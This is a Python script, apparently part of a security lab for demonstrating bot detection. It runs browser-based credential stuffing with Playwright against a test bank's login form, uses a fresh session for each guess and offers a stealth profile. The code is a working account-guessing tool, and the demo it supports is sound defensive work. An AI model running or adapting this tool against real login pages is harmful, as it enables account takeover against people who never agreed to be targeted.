"""
credential_stuffing_browser.py — credential stuffing through the real login
form in a real browser.

Challenge / scenario:
    Credential stuffing (OWASP Automated Threats OAT-008) carried out by a
    browser-based bot, not a raw HTTP client. Each guess is a full page load +
    form submit in Chromium, so the traffic looks like a browser — which is the
    whole point: this is the attack a UA- or signature-based control waves
    through and that Bot Defense is meant to stop on the automation score.
XC signal produced:
    Bot Defense credential-stuffing / automated login detection, plus (if you
    also left the app's own gaps open) the auth-service enumeration signal —
    the app returns a distinct error for a bad password vs. a good one.

Walks a password list against one account, each attempt in a fresh browser
context (clean cookies/storage), stopping at the first that reaches the OTP
step. The seeded accounts all use 'password123', which is in the built-in list,
so against an undefended lab this finds it — the demo is watching XC stop the
guessing before it gets there.

Usage:
    python3 browser/credential_stuffing_browser.py                         # alice vs built-in list
    python3 browser/credential_stuffing_browser.py --email victim@nimbusbank.io
    python3 browser/credential_stuffing_browser.py --passwords /path/to/list.txt
    python3 browser/credential_stuffing_browser.py --profile stealth --delay 0.5

Lab-only. Point it at nothing you do not own.
"""

from __future__ import annotations

import argparse
import sys
import time

sys.path.insert(0, __file__.rsplit("/", 1)[0])
from _browser import (BASE_URL, PROFILES, launch, login_via_ui, new_context,
                      resolve_user)
from config import SAMPLE_PASSWORDS, SEEDED_USERS  # noqa: E402
from playwright.sync_api import sync_playwright


def load_passwords(path: str | None) -> list[str]:
    if not path:
        return list(SAMPLE_PASSWORDS)
    with open(path) as fh:
        return [line.strip() for line in fh if line.strip()]


def main() -> int:
    ap = argparse.ArgumentParser(description="Browser-driven credential stuffing against the login form.")
    ap.add_argument("--user", default="alice",
                    help="seeded username whose email to target (default: alice)")
    ap.add_argument("--email", default=None,
                    help="target email directly, overriding --user")
    ap.add_argument("--passwords", default=None,
                    help="path to a password list (default: the built-in sample list)")
    ap.add_argument("--profile", default="honest", choices=PROFILES,
                    help="launch profile (default: honest)")
    ap.add_argument("--delay", type=float, default=0.1, help="seconds between attempts")
    ap.add_argument("--headed", action="store_true", help="show the browser (desktop only)")
    args = ap.parse_args()

    if args.email:
        email = args.email
    else:
        email, _ = resolve_user(args.user if args.user in SEEDED_USERS else "alice")

    passwords = load_passwords(args.passwords)
    print(f"Target: {BASE_URL}/login")
    print(f"Account: {email}   guesses: {len(passwords)}   profile: {args.profile}")
    print("lab-only — generating browser-based credential-stuffing traffic\n")

    attempts = 0
    found = None
    start = time.time()
    with sync_playwright() as pw:
        browser = launch(pw, args.profile, headed=args.headed)
        try:
            for pw_guess in passwords:
                attempts += 1
                # Fresh context per guess: no carried-over cookies, exactly as a
                # stuffing tool rotates sessions.
                context = new_context(browser, args.profile)
                page = context.new_page()
                try:
                    ok = login_via_ui(page, email, pw_guess, args.profile)
                finally:
                    context.close()
                marker = "HIT" if ok else "miss"
                print(f"  [{attempts:>3}] {pw_guess:<16} -> {marker}")
                if ok:
                    found = pw_guess
                    break
                if args.delay:
                    time.sleep(args.delay)
        finally:
            browser.close()

    elapsed = time.time() - start
    print("\n--- report ---")
    print(f"attempts:  {attempts}")
    print(f"result:    {'FOUND password=' + found if found else 'no hit in list'}")
    print(f"elapsed:   {elapsed:.1f}s")
    if found:
        print("\nAgainst an undefended lab this succeeds. With XC Bot Defense on the\n"
              "login route, the attempts should score as automation and be\n"
              "challenged/blocked before a hit — that is the before/after to demo.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
